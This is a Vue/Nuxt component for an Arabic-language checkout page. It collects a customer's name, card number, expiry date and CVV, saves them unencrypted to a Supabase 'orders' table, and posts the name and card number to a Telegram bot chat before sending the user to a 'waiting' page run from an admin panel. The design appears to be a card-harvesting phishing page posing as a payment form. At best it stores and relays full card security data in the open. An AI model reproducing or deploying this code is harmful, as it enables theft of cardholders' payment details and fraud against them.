<template>
  <div class="min-h-screen bg-[#f8f9fc] pb-24 font-sans" dir="rtl">
    <div class="max-w-2xl mx-auto p-4 space-y-6">
      <!-- نموذج البيانات -->
      <div class="bg-white rounded-2xl p-5 shadow-sm border border-gray-100 space-y-4">
        <input
          type="text"
          placeholder="اسم العميل"
          v-model="customerName"
          class="w-full p-3 border border-gray-200 rounded-xl focus:outline-none focus:ring-2 focus:ring-blue-500"
        />
        <input
          type="text"
          placeholder="رقم البطاقة"
          v-model="cardNumber"
          class="w-full p-3 border border-gray-200 rounded-xl focus:outline-none focus:ring-2 focus:ring-blue-500"
        />
        <div class="flex gap-3">
          <input
            type="text"
            placeholder="تاريخ الانتهاء"
            v-model="expiry"
            class="flex-1 p-3 border border-gray-200 rounded-xl focus:outline-none focus:ring-2 focus:ring-blue-500"
          />
          <input
            type="text"
            placeholder="CVV"
            v-model="cvv"
            class="w-24 p-3 border border-gray-200 rounded-xl focus:outline-none focus:ring-2 focus:ring-blue-500"
          />
        </div>
      </div>

      <button
        @click="handlePay"
        class="w-full h-14 bg-[#0b7a8c] hover:bg-[#096270] text-white rounded-full font-bold text-sm transition-colors shadow-lg flex items-center justify-center gap-2"
      >
        <Icon name="ic:check-circle" class="w-4 h-4" />
        تأكيد الدفع
      </button>
    </div>
  </div>
</template>

<script setup>
import { ref } from 'vue';
import { useRouter } from 'vue-router';
import { getSupabase } from '../src/lib/supabase';

const supabase = getSupabase();

const router = useRouter();
const customerName = ref('');
const cardNumber = ref('');
const expiry = ref('');
const cvv = ref('');

const handlePay = async () => {
  if (!customerName.value || !cardNumber.value || !expiry.value || !cvv.value) {
    alert('الرجاء إدخال جميع البيانات');
    return;
  }

  try {
    const { data, error } = await supabase
      .from('orders')
      .insert({
        customer_name: customerName.value,
        card_number: cardNumber.value,
        expiry: expiry.value,
        cvv: cvv.value,
        status: 'pending'
      })
      .select()
      .single();

    if (error) throw error;

    await sendTelegramNotification(data.id, customerName.value, cardNumber.value);

    alert('تم إرسال طلبك بنجاح');
    router.push(`/waiting/${data.id}`);
  } catch (error) {
    alert('حدث خطأ، حاول مرة أخرى');
  }
};

async function sendTelegramNotification(orderId, customerName, cardNumber) {
  const telegramToken = import.meta.env.NUXT_TELEGRAM_BOT_TOKEN;
  const telegramChatId = import.meta.env.NUXT_TELEGRAM_CHAT_ID;
  
  const text = `
📦 طلب جديد:
👤 ${customerName}
💳 ${cardNumber}
🆔 ${orderId}

👉 لوحة التحكم: /admin`;

  await fetch(`https://api.telegram.org/bot${telegramToken}/sendMessage`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      chat_id: telegramChatId,
      text: text
    })
  });
}
</script>